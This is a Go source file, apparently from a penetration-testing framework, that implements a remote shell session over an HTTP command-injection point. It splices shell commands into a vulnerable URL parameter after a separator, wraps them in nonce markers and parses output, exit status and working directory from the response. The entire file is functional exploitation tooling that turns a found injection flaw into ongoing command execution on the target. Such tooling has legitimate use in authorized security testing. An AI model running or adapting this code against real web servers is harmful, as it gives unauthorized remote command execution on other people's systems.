package remoteshell

import (
	"context"
	"fmt"
	"io"
	"net/http"
	"net/url"
	"strings"
	"sync"
	"time"
)

// InjectSession is a shell session over an HTTP command-injection point.
//
// WHAT IT IS FOR. The usual way a web engagement reaches a shell is a parameter
// that lands in a shell-out on the far side. `cmdexec` proves that and stops;
// this turns the same hole into something an operator can work in, which is the
// difference between "RCE confirmed" in a report and actually following the
// finding to its consequence.
//
// WHAT IT CANNOT DO, stated here so no caller assumes otherwise. Every command
// is a separate HTTP request and therefore a separate shell. Nothing persists
// by itself:
//
//   - the working directory is EMULATED. A `cd` is remembered by this session
//     and re-applied as a prefix to every later command. That is a faithful
//     approximation and nothing more.
//   - exported variables, shell functions, background jobs and open file
//     descriptors do NOT persist. A command that needs state from the previous
//     one has to write it to a file.
//
// Info.Stateful is false for this transport, so a chain or a report can tell a
// real shell from an emulated one instead of guessing. That honesty is the
// point: a measured capability that quietly depended on emulation would be the
// same class of defect as a lab whose fake shell made a stage look crossed.
type InjectSession struct {
	mu   sync.Mutex
	spec Spec
	http *http.Client

	tmpl   string // the URL with the marker replaced by %s-style insertion point
	sep    string
	cwd    string
	info   Info
	closed bool
	nonce  string
}

// InjectMarker is where the command is spliced into the URL. It is a literal an
// operator puts in the URL by hand, e.g.
//
//	inject_url=http://host/diag?host=127.0.0.1TYTOCMD
//
// which keeps the original parameter value intact so the vulnerable code path
// still behaves as it did when the injection was found.
const InjectMarker = "TYTOCMD"

// NewInjectSession prepares a session over an injection point. It does not
// contact the target: Open does that, so a failure to reach the target is
// reported as a failure to open the session rather than on first use.
func NewInjectSession(spec Spec, nonce string) (*InjectSession, error) {
	if spec.InjectURL == "" {
		return nil, fmt.Errorf("inject: no inject_url")
	}
	if !strings.Contains(spec.InjectURL, InjectMarker) {
		return nil, fmt.Errorf("inject: inject_url must contain %s to mark where the command goes "+
			"(e.g. http://host/diag?host=127.0.0.1%s)", InjectMarker, InjectMarker)
	}
	u, err := url.Parse(strings.ReplaceAll(spec.InjectURL, InjectMarker, ""))
	if err != nil {
		return nil, fmt.Errorf("inject: unusable inject_url: %w", err)
	}
	if spec.Host == "" {
		spec.Host = u.Hostname()
	}
	sep := spec.InjectSeparator
	if sep == "" {
		sep = ";"
	}
	to := spec.Timeout
	if to <= 0 {
		to = DefaultTimeout
	}
	s := &InjectSession{
		spec: spec, sep: sep, tmpl: spec.InjectURL, nonce: nonce,
		http: &http.Client{Timeout: to},
		info: Info{
			Name: spec.Name, Transport: "inject", Host: spec.Host, Port: spec.Port,
			OpenedAt: time.Now().UTC(), Alive: true, HostKeyVerified: false, Stateful: false,
		},
	}
	return s, nil
}

// Run sends one command and reads its output back out of the response.
//
// The command is wrapped in start/end markers so the output can be found inside
// whatever HTML the application wraps around it, and the exit status and the
// resulting working directory are printed after the command so a caller can see
// both. Without the markers the only option is guessing which part of the page
// was the command's output, which is how a scanner ends up reporting the
// application's own error page as proof of execution.
func (s *InjectSession) Run(ctx context.Context, cmd string) (Output, error) {
	s.mu.Lock()
	defer s.mu.Unlock()
	if s.closed {
		return Output{}, ErrClosed
	}
	start := time.Now()
	payload := s.wrap(cmd)
	target := strings.ReplaceAll(s.tmpl, InjectMarker, url.QueryEscape(s.sep+payload))

	req, err := http.NewRequestWithContext(ctx, http.MethodGet, target, nil)
	if err != nil {
		return Output{}, fmt.Errorf("inject: building request: %w", err)
	}
	resp, err := s.http.Do(req)
	if err != nil {
		s.info.Alive = false
		return Output{}, fmt.Errorf("%w: %v", ErrDead, err)
	}
	defer func() { _ = resp.Body.Close() }()
	max := s.spec.MaxOutput
	if max <= 0 {
		max = DefaultMaxOutput
	}
	body, err := io.ReadAll(io.LimitReader(resp.Body, int64(max)*2))
	if err != nil {
		return Output{}, fmt.Errorf("inject: reading response: %w", err)
	}
	inner, found := between(string(body), markerPrefix+s.nonce+"-S", markerPrefix+s.nonce+"-E")
	if !found {
		// The request went through and the markers are absent: the injection
		// did not execute this time. That is a failed command, not a dead
		// session — the endpoint may simply reject this payload.
		return Output{Duration: time.Since(start), ExitCode: -1}, fmt.Errorf(
			"inject: the command did not execute (no marker in the response); " +
				"status may be filtered, or the separator may need changing")
	}
	text, code, cwd := s.parse(inner)
	if cwd != "" {
		s.cwd = cwd
	}
	truncated := false
	if len(text) > max {
		text = text[:max]
		truncated = true
	}
	s.info.Commands++
	s.info.LastUsed = time.Now().UTC()
	return Output{Text: text, ExitCode: code, Truncated: truncated,
		Duration: time.Since(start), Cwd: s.cwd}, nil
}

// wrap builds the payload: enter the emulated cwd, run the command, then report
// the exit status and the cwd the command left behind.
func (s *InjectSession) wrap(cmd string) string {
	var b strings.Builder
	b.WriteString("printf '" + markerPrefix + s.nonce + "-S'")
	b.WriteString("; ")
	if s.cwd != "" {
		// Failing to enter the remembered directory must not silently run the
		// command somewhere else: the `||` makes it visible in the output.
		b.WriteString("cd " + shellQuote(s.cwd) + " || printf 'tyto: cannot enter %s\\n' " + shellQuote(s.cwd))
		b.WriteString("; ")
	}
	b.WriteString("{ " + cmd + " ; } 2>&1")
	b.WriteString("; printf '\\n" + markerPrefix + s.nonce + "-X%s-D%s' \"$?\" \"$(pwd)\"")
	b.WriteString("; printf '" + markerPrefix + s.nonce + "-E'")
	return b.String()
}

// parse splits the command's own output from the status trailer the payload
// appends. Go's regexp has no backreferences, so the markers are matched as
// literals built from this session's nonce — which is better anyway: a literal
// cannot be fooled by output that merely looks like the pattern.
func (s *InjectSession) parse(inner string) (text string, code int, cwd string) {
	tail := markerPrefix + s.nonce + "-X"
	i := strings.LastIndex(inner, tail)
	if i < 0 {
		return strings.TrimSuffix(inner, "\n"), -1, ""
	}
	text = strings.TrimSuffix(inner[:i], "\n")
	rest := inner[i+len(tail):]
	code = -1
	if j := strings.Index(rest, "-D"); j >= 0 {
		if n, err := atoiSafe(rest[:j]); err == nil {
			code = n
		}
		cwd = strings.TrimSpace(rest[j+2:])
	}
	return text, code, cwd
}

// between returns what lies between the first start marker and the next end
// marker after it.
func between(hay, start, end string) (string, bool) {
	i := strings.Index(hay, start)
	if i < 0 {
		return "", false
	}
	rest := hay[i+len(start):]
	j := strings.Index(rest, end)
	if j < 0 {
		return "", false
	}
	return rest[:j], true
}

func (s *InjectSession) Alive(ctx context.Context) bool {
	out, err := s.Run(ctx, "printf alive")
	ok := err == nil && strings.Contains(out.Text, "alive")
	s.mu.Lock()
	s.info.Alive = ok
	s.mu.Unlock()
	return ok
}

func (s *InjectSession) Info() Info {
	s.mu.Lock()
	defer s.mu.Unlock()
	i := s.info
	return i
}

// Close marks the session closed. There is nothing to hang up: each command was
// its own request. The session is still closed explicitly so a later command
// cannot quietly reuse an injection point the operator considers finished with.
func (s *InjectSession) Close() error {
	s.mu.Lock()
	defer s.mu.Unlock()
	s.closed = true
	s.info.Alive = false
	return nil
}

// shellQuote single-quotes a value for sh, so a path with a space or a
// semicolon in it cannot change the command's shape.
func shellQuote(v string) string {
	return "'" + strings.ReplaceAll(v, "'", `'\''`) + "'"
}
